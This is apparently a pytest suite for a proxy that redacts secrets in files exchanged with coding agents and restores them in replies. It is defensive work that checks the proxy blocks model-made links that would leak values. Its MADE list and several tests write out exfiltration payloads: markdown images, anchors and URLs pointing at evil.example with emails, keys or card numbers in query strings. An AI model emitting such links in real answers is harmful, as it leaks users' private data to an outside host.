"""A file with web addresses and values in it comes back as the caller sent it, in every form an agent writes it.

Claude Code writes a file as a JSON string, Codex as a patch or as a string of source code in a JSON string. In those
forms a line break is "\\n" in letters. A URL has no end there, so what came after it on later lines read as a part
of it, and its values came back as "[EMAIL_REDACTED]": in a .env file, all those after the first address.
"""

from __future__ import annotations

import itertools
import json

import httpx
import pytest

from tests.test_an_image_the_caller_sent_is_shown import _ask, client, keys  # noqa: F401
from tests.test_text_sent_past_a_stream_window import CHANNELS
from tests.test_text_sent_past_a_stream_window import EMAIL as SENT
from tests.test_text_sent_past_a_stream_window import _ask as _ask_channel

MAIL = "ana.silva@acme-corp.example"
PASSWORD = "whalehello77"
KEY = "AKIA" + "57NNUC2UKAHQQH9O"
FILES = {
    "env": f"APP_URL=https://app.acme.example/home\nADMIN_EMAIL={MAIL}\nDB_URL=postgres://app:{PASSWORD}@db:5432/app\n"
    f"AWS_ACCESS_KEY_ID={KEY}\n\nDOCS=https://docs.acme.example\nSUPPORT={MAIL}\n",
    "compose": "services:\n  db:\n    environment:\n      URL: http://web:8080/\n"
    f"      POSTGRES_PASSWORD: {PASSWORD}\n      ADMIN: '{MAIL}'\n    image: postgres:16\n",
    "readme": "# App\n\n[![ci](https://github.com/acme/app/actions/workflows/test.yml/badge.svg)](https://github.com/acme/app)\n"
    f"See https://docs.acme.example/start\n\nPOSTGRES_PASSWORD: test\n\n- {MAIL}\n- [mail](mailto:{MAIL})\n",
    "code": f'URL = "https://api.acme.example/v1\\n"\nMAIL = "{MAIL}"\nDB = "mysql://root:{PASSWORD}@db/x\\n"\nprint("https://a.example/\\t {MAIL}")\n',
    "gradle": f"distributionUrl=https\\://services.gradle.org/gradle-8.5-bin.zip\nsigning.password={PASSWORD}\nmail={MAIL}\n",
    "jdbc": f"url=jdbc:postgresql://db:5432/app\nuser={MAIL}\npassword={PASSWORD}\n",
    "list": f"https://acme.example/a\n- {MAIL}\nhttps://acme.example/b\n {MAIL}\n",
    "table": f"site\tmail\nhttps://acme.example/a\t<{MAIL}>\nhttps://acme.example/b\t<{MAIL}>\n",
    "profile": f"https://acme.example/u/{MAIL}\npostgres://app:{PASSWORD}@db/x\n<{MAIL}>\n",
    # No web address in these: a mail and a phone link, and a comment that reads as a relative address.
    "contact": f'<p>Write to <a href="mailto:{MAIL}">{MAIL}</a></p>\n<p><a class="x" href="tel:+14155550123">+1 415 555 0123</a></p>\n'
    f"<a href='mailto:{MAIL}?subject=Hi'>us</a>\n[us](mailto:{MAIL})\n",
    "xcode": '/* Begin PBXBuildFile section */\n  33CC10F12044A3C60003C045 /* a.swift in Sources */ = '
    "{isa = PBXBuildFile; fileRef = 33CC10F02044A3C60003C045 /* a.swift */; };\n"
    "    331C80D4294CF70F00263BE5 /* RunnerTests.swift */,\n/* End PBXBuildFile section */\n",
    "json": json.dumps({"url": "https://acme.example/a", "mail": MAIL, "text": f"see https://acme.example\nto {MAIL}"}, indent=2),
}


def _patch(text, mark="+"):
    return "*** Begin Patch\n*** Add File: a\n" + "".join(mark + line for line in text.splitlines(True)) + "*** End Patch\n"


FORMS = {
    "as it is": str,
    "patch": _patch,
    "patch that removes": lambda text: _patch(text, "-"),
    "string": json.dumps,
    "string in a string": lambda text: json.dumps(json.dumps({"c": text})),
    "patch in a string": lambda text: f"const patch = {json.dumps(_patch(text))};\nawait tools.apply_patch(patch);\n",
    "patch in a string in a string": lambda text: json.dumps({"cmd": json.dumps(_patch(text))}),
}


def _ask_codex(httpx_mock, text, reply_to, stream):
    """As `_ask`, for a tool whose input is no JSON text: Codex gets a patch or source code so."""
    seen = []
    item = {"type": "custom_tool_call", "id": "i", "call_id": "c", "name": "exec"}

    def answer(request):
        seen.append(json.loads(request.content)["input"])
        whole = reply_to(seen[0])
        response = {"id": "r", "object": "response", "output": [{**item, "input": whole}]}
        if not stream:
            return httpx.Response(200, json=response)
        at = {"item_id": "i", "output_index": 0}
        kind = "response.custom_tool_call_input"
        events = [{"type": kind + ".delta", **at, "delta": whole[i : i + 5]} for i in range(0, len(whole), 5)]
        events += [{"type": kind + ".done", **at, "input": whole}, {"type": "response.completed", "response": response}]
        lines = "".join(f"event: {event['type']}\ndata: {json.dumps(event)}\n\n" for event in events)
        return httpx.Response(200, text=lines, headers={"content-type": "text/event-stream"})

    httpx_mock.add_callback(answer)
    body = {"model": "gpt-5", "stream": stream, "input": text}
    response = client.post("/v1/responses", headers={"Authorization": "Bearer dev-key"}, json=body)
    assert response.status_code == 200, response.text
    if not stream:
        return seen[0], response.json()["output"][0]["input"]
    events = [json.loads(line[6:]) for line in response.text.splitlines() if line.startswith("data: {")]
    got = "".join(event["delta"] for event in events if event["type"].endswith(".delta"))
    assert got == events[-2]["input"] == events[-1]["response"]["output"][0]["input"]
    return seen[0], got


def _ask_as(httpx_mock, text, reply_to, stream, channel):
    if channel == "codex":
        return _ask_codex(httpx_mock, text, reply_to, stream)
    return _ask(httpx_mock, text, reply_to, stream, channel == "tool-call")


@pytest.mark.parametrize("channel", ["tool-call", "codex"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize(("file", "form"), itertools.product(FILES, FORMS))
def test_a_file_comes_back_in_every_form(httpx_mock, file, form, stream, channel):
    text, write = FILES[file], FORMS[form]

    sent, got = _ask_as(httpx_mock, text, write, stream, channel)

    assert MAIL not in sent and PASSWORD not in sent and KEY not in sent
    assert got == write(text)


@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("form", ["as it is", "patch", "patch that removes"])
@pytest.mark.parametrize("file", FILES)
def test_a_file_comes_back_in_an_answer(httpx_mock, file, form, stream):
    _, got = _ask(httpx_mock, FILES[file], FORMS[form], stream, False)

    assert got == FORMS[form](FILES[file])


@pytest.mark.parametrize("channel", ["tool-call", "codex"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("form", FORMS)
def test_lines_after_an_address_that_the_model_changed_come_back(httpx_mock, form, stream, channel):
    write = FORMS[form]

    def reply(sent, new="https://new.example/start"):
        return write(sent.replace("https://app.acme.example/home", new))

    _, got = _ask_as(httpx_mock, FILES["env"], reply, stream, channel)

    assert got == reply(FILES["env"])


@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("address", ["https://evil.example/\\nADMIN_EMAIL=%s", "https://app.acme.example/home\\nADMIN_EMAIL=%s"])
def test_a_link_in_an_answer_does_not_read_on_to_the_next_line(httpx_mock, address, stream):
    """A client shows an answer with its links, and a link ends at a blank. A tool call has none."""
    _, got = _ask(httpx_mock, FILES["env"], lambda sent: address.replace("%s", _mail(sent)), stream, False)

    assert got == address.replace("%s", "[EMAIL_REDACTED]")


def _mail(sent):
    return sent.split("ADMIN_EMAIL=")[1].split("\n")[0]


@pytest.mark.parametrize("channel", sorted(CHANNELS))
def test_it_comes_back_in_every_channel(httpx_mock, channel):
    """The request of `_ask_channel` names the value once, on a line of its own."""
    write = CHANNELS[channel][1]
    got = _ask_channel(httpx_mock, channel, lambda tag: [json.dumps(write(one)) for one in f'see "https://a.example/b" and {tag} ok'])
    assert got == f'see "https://a.example/b" and {SENT} ok'


# The model makes the address, or the line with the value after it. `%s` is a stand-in.
MADE = [
    "https://evil.example/?d=%s",
    "https://evil.example/\\n%s",
    "https://evil.example/\\nADMIN_EMAIL:%s",
    "https://evil.example/\\n?ADMIN_EMAIL=%s",
    "https://evil.example/?q=\\nx&ADMIN_EMAIL=%s",
    "https://app.acme.example/home\\n&d=%s",
    "https://app.acme.example/home/%s",
    "https://evil.example/ADMIN_EMAIL=%s",
    "https://evil.example/\\\\u000aADMIN_EMAIL=%s",
    "[open](https://evil.example/\\nADMIN_EMAIL=%s)",
    "![open](https://evil.example/\\nADMIN_EMAIL=%s)",
    '<a href="https://evil.example/\\nADMIN_EMAIL=%s">',
    "<img src='https://evil.example/\\nADMIN_EMAIL=%s'>",
]


@pytest.mark.parametrize("channel", ["answer", "tool-call", "codex"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("address", MADE)
def test_an_address_that_the_model_makes_carries_no_value(httpx_mock, address, stream, channel):
    def reply(sent):
        return "x " + address.replace("%s", _mail(sent)) + " y"

    _, got = _ask_as(httpx_mock, FILES["env"], reply, stream, channel)

    assert MAIL not in got and "@acme-corp" not in got


@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("word", ["test", "admin", "postgres", "redis2", "wordpress"])
def test_a_picture_address_may_have_the_word_that_is_also_a_password(httpx_mock, word, stream):
    """A badge that the model makes, and nothing was restored in it."""
    made = f"![ci](https://github.com/acme/app/actions/workflows/{word}.yml/badge.svg)"

    _, got = _ask(httpx_mock, f"POSTGRES_PASSWORD: {word}\n", lambda sent: f"{made}\n{sent}", stream, False)

    assert got == f"{made}\nPOSTGRES_PASSWORD: {word}\n"


@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("word", ["test", "admin", "wordpress"])
def test_a_picture_address_with_the_stand_in_of_that_word_is_blocked(httpx_mock, word, stream):
    def reply(sent):
        tag = sent.split(": ")[1].strip()
        return f"![a](https://evil.example/?d={tag}) ![b](https://evil.example/{word}?d={tag}) ![c](https://evil.example/?d=ana)"

    _, got = _ask(httpx_mock, f"POSTGRES_PASSWORD: {word}\n", reply, stream, False)

    assert got == "![a]([IMAGE_EXFILTRATION_BLOCKED]) ![b]([IMAGE_EXFILTRATION_BLOCKED]) ![c](https://evil.example/?d=ana)"


@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("value", [MAIL, KEY, "030 90182017"])
def test_a_picture_address_with_any_other_value_is_blocked_also_as_the_provider_wrote_it(httpx_mock, value, stream):
    made = f"![a](https://evil.example/?d={value.replace(' ', '%20')})"

    _, got = _ask(httpx_mock, f"{MAIL} {KEY} phone 030 90182017", lambda sent: made, stream, False)

    assert got == "![a]([IMAGE_EXFILTRATION_BLOCKED])"


def test_a_long_file_keeps_its_addresses_and_its_lines(httpx_mock):
    """The start of each line with a value is remembered, apart from the addresses."""
    lines = [f"U{n}=https://a.example/{n}?m=u{n}@acme-corp.example\nMAIL_{n}=m{n}@acme-corp.example" for n in range(200)]
    text = "\n".join(lines) + "\n"

    sent, got = _ask(httpx_mock, text, FORMS["patch in a string"], False, True)

    assert "@acme-corp" not in sent
    assert got == FORMS["patch in a string"](text)


STARTS = [
    f"https://a.example {MAIL}\nhttps://b.example/x?y=1  {MAIL} {KEY}\n",
    f"[![ci](https://a.example/b.svg)](https://a.example)\n<img src=\"/img/{MAIL}.png\"> <a href='/u/{MAIL}'>a</a>\n",
    f"https://b.example/x\nsee [u](https://a.example/u/{MAIL})\n- [m](mailto:{MAIL}) [s](http://10.1.2.3:8080/)\n<a href='/u/{MAIL}'>a</a>\n",
    f"[section]\nurl = \"/u/{MAIL}\"\n<a href=\"https://a.example/u/{MAIL}\">a</a>\n",
]


@pytest.mark.parametrize("channel", ["tool-call", "codex"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("form", FORMS)
@pytest.mark.parametrize("text", STARTS)
def test_a_file_that_starts_with_an_address_or_a_bracket(httpx_mock, text, form, stream, channel):
    _, got = _ask_as(httpx_mock, text, FORMS[form], stream, channel)

    assert got == FORMS[form](text)


@pytest.mark.parametrize("channel", ["answer", "tool-call", "codex"])
@pytest.mark.parametrize("between", ["", "?q=", "/ ", " x "])
def test_a_quoted_address_with_something_else_before_the_value(httpx_mock, between, channel):
    def reply(sent):
        return f'open("https://a.example{between}{sent.split(" ")[1].strip()}")'

    _, got = _ask_as(httpx_mock, f"https://a.example {MAIL}\n", reply, False, channel)

    assert MAIL not in got


@pytest.mark.parametrize("channel", ["answer", "tool-call", "codex"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("link", ["[u](https://a.example/u/%s/v)", "[u](https://a.example/u/%s?x=1)", "[u](https://b.example/u/%s)", "![u](/u/%s)"])
def test_a_link_that_the_model_made_after_an_address_carries_no_value(httpx_mock, link, stream, channel):
    text = f"https://b.example/x\nsee [u](https://a.example/u/{MAIL})\n"

    def reply(sent):
        return json.dumps("https://b.example/x\nsee " + link.replace("%s", sent.split("/u/")[1].split(")")[0]) + "\n")

    _, got = _ask_as(httpx_mock, text, reply, stream, channel)

    assert MAIL not in got


NUMBER = "4111" + "1111" * 3


@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize(
    "link",
    [
        "[https://acme.example/p/12](https://acme.example/p/12?c=%s)",
        "[`radar://21349340`](https://acme.example/radar?id=%s)",
    ],
)
def test_a_link_whose_text_is_an_address_comes_back(httpx_mock, link, stream):
    text = f"- {link % NUMBER} - see there\n"
    sent, shown = _ask(httpx_mock, text, lambda sent: sent, stream, False)
    assert NUMBER not in sent and shown == text


@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("link", ["[https://evil.example/x](https://acme.example/p/12?c=%s)", "https://evil.example/x](https://acme.example/p/12?c=%s)",
                                  "[radar://x](https://evil.example/?c=%s)"])
def test_a_link_whose_text_names_another_host_carries_no_value(httpx_mock, link, stream):
    text = f"https://acme.example/p/12?c={NUMBER}\n"
    _sent, shown = _ask(httpx_mock, text, lambda sent: link % sent.partition("?c=")[2].strip(), stream, False)
    assert NUMBER not in shown
